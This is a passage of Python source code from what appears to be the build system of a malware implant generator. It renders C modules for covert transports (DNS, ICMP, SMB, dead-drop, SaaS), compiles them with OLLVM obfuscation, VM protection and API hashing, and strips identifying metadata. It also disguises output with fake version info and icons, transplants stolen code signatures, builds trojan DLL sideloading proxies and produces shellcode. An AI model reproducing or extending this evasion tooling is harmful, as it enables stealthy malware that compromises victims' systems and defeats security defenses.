    for ext in ["c", "h"]:
        tmpl = jinja_env_mod.get_template(f"mod_sysinfo.{ext}.j2")
        (build_dir / f"mod_sysinfo.{ext}").write_text(tmpl.render(**ctx))

    for name in ["builtin_tools", "mod_bof", "mod_loader"]:
        for ext in ["c", "h"]:
            tmpl = jinja_env.get_template(f"{name}.{ext}.j2")
            (build_dir / f"{name}.{ext}").write_text(tmpl.render(**ctx))

    transport_templates = {
        "dns": "transport_dns",
        "ws": "transport_ws",
        "icmp": "transport_icmp",
        "deaddrop": "transport_deaddrop",
        "saas": "transport_saas",
        "smb": "transport_smb",
    }
    for tr in transports:
        tmpl_base = transport_templates.get(tr)
        if tmpl_base:
            for ext in ["c", "h"]:
                try:
                    tmpl = jinja_env.get_template(f"{tmpl_base}.{ext}.j2")
                    (build_dir / f"{tmpl_base}.{ext}").write_text(tmpl.render(**ctx))
                except Exception:
                    pass

    for mod in config.get("capabilities", []):
        mod_name = mod["name"]
        for ext in ["c", "h"]:
            tmpl_name = f"mod_{mod_name}.{ext}.j2"
            try:
                tmpl = jinja_env_mod.get_template(tmpl_name)
            except Exception:
                continue
            ctx_mod = {**ctx, "mod": mod}
            (build_dir / f"mod_{mod_name}.{ext}").write_text(tmpl.render(**ctx_mod))

    disguise = config.get("disguise") or {}
    if disguise:
        vi = disguise.get("version_info", {})
        file_ver = vi.get("file_version", "") or "1.0.0"
        product_ver = vi.get("product_version", "") or "1.0.0"

        def ver_quad(v: str) -> str:
            if not v or not v.strip():
                return "1,0,0,0"
            parts = (v.split(".") + ["0", "0", "0", "0"])[:4]
            return ",".join(p if p.isdigit() else "0" for p in parts)

        rc_ctx = {
            "icon_path": "",
            "file_version_quad": ver_quad(file_ver),
            "product_version_quad": ver_quad(product_ver),
            "version_info": {
                "company": vi.get("company", ""),
                "description": vi.get("description", ""),
                "file_version": file_ver,
                "internal_name": vi.get("internal_name", "") or config.get("name", "app"),
                "copyright": vi.get("copyright", ""),
                "original_filename": vi.get("original_filename", "") or proxy_dll_name,
                "product_name": vi.get("product_name", ""),
                "product_version": product_ver,
            },
            "manifest_enabled": disguise.get("manifest", False),
            "uac_level": disguise.get("uac_level", "asInvoker"),
        }

        icon_id = disguise.get("icon_id", "")
        if icon_id:
            icon_src = ICON_DIR / icon_id
            if icon_src.exists():
                icon_dst = build_dir / "app.ico"
                shutil.copy2(icon_src, icon_dst)
                rc_ctx["icon_path"] = "app.ico"

        pad_mb = int(disguise.get("pad_size_mb", 0) or 0)
        if pad_mb > 0:
            pad_bytes = min(pad_mb, 500) * 1024 * 1024
            (build_dir / "pad_data.bin").write_bytes(os.urandom(pad_bytes))
            rc_ctx["pad_file"] = "pad_data.bin"
        else:
            rc_ctx["pad_file"] = ""

        rc_tmpl = jinja_env.get_template("resources.rc.j2")
        (build_dir / "resources.rc").write_text(rc_tmpl.render(**rc_ctx))

    seal_pem = config.pop("saas_privkey_pem", "")
    (build_dir / ".seal_privkey.pem").write_text(seal_pem)
    sign_pem = config.pop("server_sign_privkey_pem", "")
    (build_dir / ".server_sign_privkey.pem").write_text(sign_pem)
    (build_dir / "build_config.json").write_text(json.dumps(config, indent=2))

    api_hashing = config.get("obfuscation", {}).get("api_hashing")
    if api_hashing:
        for c_file in sorted(build_dir.glob("*.c")):
            src = c_file.read_text()
            if "api_hash.h" in src:
                continue
            lines = src.split('\n')
            insert_idx = 0
            for i, line in enumerate(lines):
                if line.lstrip().startswith("#include"):
                    insert_idx = i + 1
            lines.insert(insert_idx, '#include "api_hash.h"')
            c_file.write_text('\n'.join(lines))

    return build_dir


def _write_obf_yaml(build_dir: Path, obf: dict, level: str = "strong") -> Path:
    depth = "2" if level == "strong" else "1"
    splits = "3" if level == "strong" else "2"
    max_str = "4096" if level == "strong" else "512"
    max_const = "8" if level == "strong" else "4"
    max_sites = "6" if level == "strong" else "3"
    yaml_lines = [f"default_level: {level}"]
    if obf.get("substitution", True):
        yaml_lines += [f"mba:", f"  depth: {depth}"]
    if obf.get("cfg_flatten", True):
        yaml_lines += [f"block_split:", f"  max_splits_per_function: {splits}", "  min_instructions_per_block: 1"]
    if obf.get("string_obf", True):
        yaml_lines += ["string_encoding:", "  min_string_length: 1",
                        f"  max_strings_per_module: {max_str}",
                        "  prefer_lazy_decode: true", "  authenticated_mode: false"]
    yaml_lines += ["constant_encoding:", f"  max_constants_per_function: {max_const}", "  min_bit_width: 8"]
    if obf.get("bogus_cf", True):
        yaml_lines += ["indirect_dispatch:", "  enabled: true", f"  max_sites_per_function: {max_sites}"]
    obf_yaml = build_dir / f"obf_config_{level}.yaml"
    obf_yaml.write_text("\n".join(yaml_lines) + "\n")
    return obf_yaml


# Link-only flags: harmless on a link line but clang warns
# -Wunused-command-line-argument for each one on a `-c` compile.
_LINK_ONLY_FLAG_PREFIXES = ("-L", "-l", "-rtlib=", "-fuse-ld=")


def _compile_tu(cc: str, src: Path, obj: Path, base_flags: list[str],
                plugin_path: str | None, obf: dict, build_dir: Path) -> tuple[bool, str]:
    base_flags = [f for f in base_flags if not f.startswith(_LINK_ONLY_FLAG_PREFIXES)]
    if not plugin_path:
        cmd = [cc, "-O2", "-c", *base_flags, str(src), "-o", str(obj)]
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
        return r.returncode == 0, r.stderr

    for level in ("strong", "light"):
        yaml_path = _write_obf_yaml(build_dir, obf, level)
        for attempt in range(2):
            seed = secrets.randbelow(2**63) + 1
            obf_flags = [f"-fpass-plugin={plugin_path}",
                         "-mllvm", f"--obf-config={yaml_path}",
                         "-mllvm", f"--obf-seed={seed}"]
            cmd = [cc, "-O2", "-c", *base_flags, *obf_flags, str(src), "-o", str(obj)]
            r = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
            if r.returncode == 0:
                return True, ""

    cmd = [cc, "-O2", "-c", *base_flags, str(src), "-o", str(obj)]
    r = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
    return r.returncode == 0, r.stderr


def compile_source(build_dir: Path, config: dict) -> Path | None:
    target_os = config.get("target", {}).get("os", "windows")
    target_arch = config.get("target", {}).get("arch", "x64")
    output_format = config.get("execution", {}).get("output_format", "exe")
    name = config.get("name", "implant")

    sources = list(build_dir.glob("*.c"))
    if not sources:
        return None

    target_libc = config.get("target", {}).get("libc", "glibc")
    static_link  = config.get("execution", {}).get("static_link", False)

    obf = config.get("obfuscation", {}) or {}
    # If the operator asked for a protection, a missing toolchain must fail the
    # build. Silently shipping an unprotected implant is worse than no implant.
    if obf.get("ollvm") and target_os == "windows" and not has_ollvm():
        (build_dir / "compile_error.log").write_text(
            "OLLVM was requested but the OLLVM toolchain is not installed "
            "(toolchains/ollvm-mingw/bin/x86_64-w64-mingw32-gcc).")
        return None
    if (obf.get("vm_protect") and target_os == "windows" and target_arch == "x64"
            and not has_covirt()):
        (build_dir / "compile_error.log").write_text(
            "CoVirt VM protection was requested but the covirt binary is not built "
            "(toolchains/covirt/build/covirt).")
        return None
    use_ollvm = bool(obf.get("ollvm")) and target_os == "windows"
    use_covirt = (bool(obf.get("vm_protect")) and target_os == "windows"
                  and target_arch == "x64")

    if use_ollvm:
        compiler_info = OLLVM_COMPILERS.get((target_os, target_arch))
    elif target_os == "linux" and target_libc == "musl":
        # musl was asked for. Falling back to a glibc compiler makes no sense:
        # the result still needs the target's glibc. Say so plainly instead of
        # letting the linker emit "libc of the specified target requires
        # dynamic linking".
        musl = get_musl_compiler(target_arch)
        if not musl:
            (build_dir / "compile_error.log").write_text(
                f"musl was requested but no musl cross compiler is installed for "
                f"{target_arch} (need {_MUSL_HINT.get(target_arch, 'a musl cross compiler')}). "
                f"Install it, or build with libc=glibc.")
            return None
        compiler_info = musl
    elif target_os == "linux" and static_link:
        # static_link on its own: prefer musl when it exists, else the glibc compiler
        compiler_info = get_musl_compiler(target_arch) or COMPILERS.get((target_os, target_arch))
    else:
        compiler_info = COMPILERS.get((target_os, target_arch))
    if not compiler_info:
        (build_dir / "compile_error.log").write_text(
            f"Unsupported target: {target_os}/{target_arch}")
        return None

    cc = compiler_info["cc"]
    if not shutil.which(cc) and not Path(cc).exists():
        (build_dir / "compile_error.log").write_text(
            f"Compiler not found: {cc}\n"
            f"Install it (for example: apt install mingw-w64) or pick another target.")
        return None
    extra_flags = list(compiler_info["defines"])
    libs = list(compiler_info["libs"])

    # suppress compiler version string embedded in .comment/.ident sections
    if target_os == "linux":
        extra_flags.append("-fno-ident")

    plugin_path = None
    if use_ollvm:
        sysroot_flags = compiler_info.get("sysroot_flags", [])
        extra_flags += sysroot_flags
        plugin_path = get_obfus_plugin()
        runtime_path = _find_obfus_runtime(target_os)
        if runtime_path:
            libs.append(runtime_path)

    if use_covirt:
        extra_flags.append("-DCOVIRT_VM_PROTECT")

    telegram_mod = next(
        (m for m in config.get("capabilities", []) if m.get("name") == "telegram"),
        None
    )
    if telegram_mod and telegram_mod.get("standalone", False):
        extra_flags.append("-DTELEGRAM_STANDALONE")

    discord_mod = next(
        (m for m in config.get("capabilities", []) if m.get("name") == "discord"),
        None
    )
    if discord_mod and discord_mod.get("standalone", False):
        extra_flags.append("-DDISCORD_STANDALONE")

    transports = config.get("transports", [])
    if not transports:
        t = config.get("transport", "tcp")
        transports = [t] if t else ["tcp"]
    has_nontcp = any(t != "tcp" for t in transports)
    if has_nontcp:
        extra_flags.append("-DHTTP_TRANSPORT")
    if "tcp" in transports:
        extra_flags.append("-DTCP_TRANSPORT")
    if "http" in transports:
        http_port = config.get("http_port", 8443)
        extra_flags.append(f"-DHT_PORT_OVERRIDE={http_port}")
    transport_defines = {
        "dns": "DNS_TRANSPORT",
        "ws": "WS_TRANSPORT",
        "icmp": "ICMP_TRANSPORT",
        "deaddrop": "DEADDROP_TRANSPORT",
        "smb": "SMB_TRANSPORT",
        "saas": "SAAS_TRANSPORT",
    }
    for tr in transports:
        define = transport_defines.get(tr)
        if define:
            extra_flags.append(f"-D{define}")

    if output_format in ("exe", "elf"):
        out_ext = compiler_info["ext"]
    elif output_format in ("dll", "so"):
        out_ext = compiler_info["dll_ext"]
        extra_flags += ["-shared", "-fPIC"]
        if target_os == "windows":
            extra_flags.append("-DBUILD_DLL")
    elif output_format == "shellcode":
        out_ext = ".bin"
        extra_flags += ["-nostdlib", "-fPIC", "-fno-stack-protector"]
        if target_os == "linux":
            extra_flags += ["-static", "-Wl,--oformat=binary"]
        libs = []
    else:
        out_ext = compiler_info["ext"]

    if config.get("execution", {}).get("static_link"):
        extra_flags.append("-static")

    # libc="musl" must produce a self-contained binary. Without -static the musl
    # build still carries PT_INTERP=/lib/ld-musl-x86_64.so.1, which no mainstream
    # distro ships, so the implant dies with "error while loading shared libraries"
    # on Ubuntu/Debian/RHEL. Static linking is the entire reason to pick musl.
    if (target_os == "linux" and target_libc == "musl"
            and output_format not in ("shellcode",)
            and "-static" not in extra_flags):
        extra_flags.append("-static")

    out_path = build_dir / f"{name}{out_ext}"

    res_file = None
    rc_path = build_dir / "resources.rc"
    if rc_path.exists() and target_os == "windows":
        triple = "x86_64-w64-mingw32" if target_arch == "x64" else "i686-w64-mingw32"
        windres = f"{triple}-windres"
        res_path = build_dir / "resources.res"
        rc_cmd = [windres, str(rc_path), "-O", "coff", "-o", str(res_path)]
        rc_result = subprocess.run(rc_cmd, capture_output=True, text=True,
                                   timeout=30, cwd=str(build_dir))
        if rc_result.returncode == 0 and res_path.exists():
            res_file = res_path

    def_path = build_dir / "trojan_sideload.def"
    is_sideload = def_path.exists() and target_os == "windows"
    if is_sideload:
        trojan_cfg = config.get("trojan", {}) or {}
        proxy_dll = trojan_cfg.get("proxy_dll", "proxy.dll")
        out_path = build_dir / proxy_dll
        if "-shared" not in extra_flags:
            extra_flags += ["-shared"]
        if "-DBUILD_DLL" not in extra_flags:
            extra_flags.append("-DBUILD_DLL")

    if use_ollvm:
        compile_flags = [f for f in extra_flags if not f.startswith("-shared")]
        compile_flags.append(f"-I{build_dir}")
        objects = []
        errors = []
        for src in sources:
            obj = build_dir / (src.stem + ".o")
            ok, err = _compile_tu(cc, src, obj, compile_flags, plugin_path, obf, build_dir)
            if ok and obj.exists():
                objects.append(obj)
            else:
                errors.append(f"{src.name}: {err}")
        if errors:
            (build_dir / "compile_error.log").write_text("\n\n".join(errors))
            return None

        link_flags = [f for f in extra_flags if not f.startswith(("-D", "-fpass-plugin", "-mllvm"))]
        link_cmd = [cc, "-s", *link_flags, *[str(o) for o in objects]]
        if res_file:
            link_cmd.append(str(res_file))
        if is_sideload:
            link_cmd.append(str(def_path))
        link_cmd += ["-o", str(out_path), *libs]
        result = subprocess.run(link_cmd, capture_output=True, text=True, timeout=120)
        if result.returncode != 0:
            (build_dir / "compile_error.log").write_text(
                f"Link command: {' '.join(link_cmd)}\n\nSTDOUT:\n{result.stdout}\n\nSTDERR:\n{result.stderr}")
            return None
    else:
        cmd = [
            cc,
            "-O2", "-s",
            "-I", str(build_dir),
            *extra_flags,
            *[str(s) for s in sources],
        ]
        if res_file:
            cmd.append(str(res_file))
        if is_sideload:
            cmd.append(str(def_path))
        cmd += ["-o", str(out_path), *libs]
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=300)
        if result.returncode != 0:
            (build_dir / "compile_error.log").write_text(
                f"Command: {' '.join(cmd)}\n\nSTDOUT:\n{result.stdout}\n\nSTDERR:\n{result.stderr}"
            )
            return None

    if use_covirt and out_path.exists() and output_format != "shellcode":
        covirt_bin = get_covirt_bin()
        covirt_out = build_dir / f"{name}.covirt{out_path.suffix}"
        covirt_cmd = [covirt_bin, str(out_path), "-o", str(covirt_out),
                      "-vcode", "16384", "-vstack", "4096"]
        covirt_result = subprocess.run(covirt_cmd, capture_output=True, text=True, timeout=120)
        if covirt_result.returncode == 0 and covirt_out.exists():
            out_path.unlink(missing_ok=True)
            covirt_out.rename(out_path)
        else:
            (build_dir / "covirt_error.log").write_text(
                f"Command: {' '.join(covirt_cmd)}\n\nSTDOUT:\n{covirt_result.stdout}\n\nSTDERR:\n{covirt_result.stderr}"
            )
            covirt_out.unlink(missing_ok=True)

    # ── ELF hardening (Linux only) ──────────────────────────────────────────
    # Strip symbols and remove sections that reveal build toolchain / version.
    linux_harden = config.get("execution", {}).get("linux_harden", True)
    if target_os == "linux" and linux_harden and out_path.exists() and output_format != "shellcode":
        strip_bin   = compiler_info.get("strip", "strip")
        objcopy_bin = compiler_info.get("objcopy", "objcopy")
        if shutil.which(strip_bin):
            subprocess.run([strip_bin, "--strip-all", str(out_path)],
                           capture_output=True, timeout=30)
        if shutil.which(objcopy_bin):
            for sect in [".comment", ".note.gnu.build-id",
                         ".note.ABI-tag", ".gnu_debuglink"]:
                subprocess.run([objcopy_bin, "--remove-section", sect, str(out_path)],
                               capture_output=True, timeout=30)

    if target_os == "windows" and out_path.exists():
        _zero_pe_timestamp(out_path)
    disguise = config.get("disguise", {}) or {}

    donor_id = disguise.get("signature_donor", "")
    if donor_id and target_os == "windows" and out_path.exists():
        donor_path = DONOR_DIR / donor_id
        sig_path = DONOR_DIR / (donor_id + ".sig")
        if sig_path.exists():
            sig_data = sig_path.read_bytes()
        elif donor_path.exists():
            sig_data = _extract_signature(donor_path)
            if sig_data:
                sig_path.write_bytes(sig_data)
        else:
            sig_data = None
        if sig_data:
            _transplant_signature(out_path, sig_data)

    if output_format == "shellcode" and target_os == "windows":
        objcopy = compiler_info.get("strip", "strip").replace("strip", "objcopy")
        if "w64" in cc:
            objcopy = cc.replace("gcc", "objcopy")
        bin_path = build_dir / f"{name}.bin"
        subprocess.run([
            objcopy, "-O", "binary", "-j", ".text",
            str(out_path), str(bin_path)
        ], capture_output=True, timeout=30)
        if bin_path.exists():
            out_path.unlink(missing_ok=True)
            out_path = bin_path

    return _verify_artifact(out_path, target_os, output_format, build_dir)


def _verify_artifact(out_path: Path, target_os: str, output_format: str,
                     build_dir: Path) -> Path | None:
    """Confirm the compiled file is a real binary before we hand it out.

    A zero-byte file, a wrong magic number or a link step that reported success
    but wrote nothing all used to reach the download endpoint. Fail here instead.
    """
    def fail(msg: str) -> None:
        log = build_dir / "compile_error.log"
        previous = log.read_text() + "\n\n" if log.exists() else ""
        log.write_text(previous + msg)

    if not out_path.exists():
        fail(f"Build finished but the output file {out_path.name} does not exist.")
        return None
    size = out_path.stat().st_size
    if output_format == "shellcode":
        if size < 16:
            fail(f"Shellcode output is empty ({size} bytes).")
            return None
        return out_path
    if size < 1024:
        fail(f"Output file is too small to be a binary ({size} bytes).")
        return None
    head = out_path.read_bytes()[:4]
    if target_os == "windows" and head[:2] != b"MZ":
        fail(f"Output is not a valid PE file (magic {head!r}).")
        return None
    if target_os == "linux" and head != b"\x7fELF":
        fail(f"Output is not a valid ELF file (magic {head!r}).")
        return None
    if target_os == "macos" and head not in (b"\xcf\xfa\xed\xfe", b"\xce\xfa\xed\xfe"):
        fail(f"Output is not a valid Mach-O file (magic {head!r}).")
        return None
    return out_path
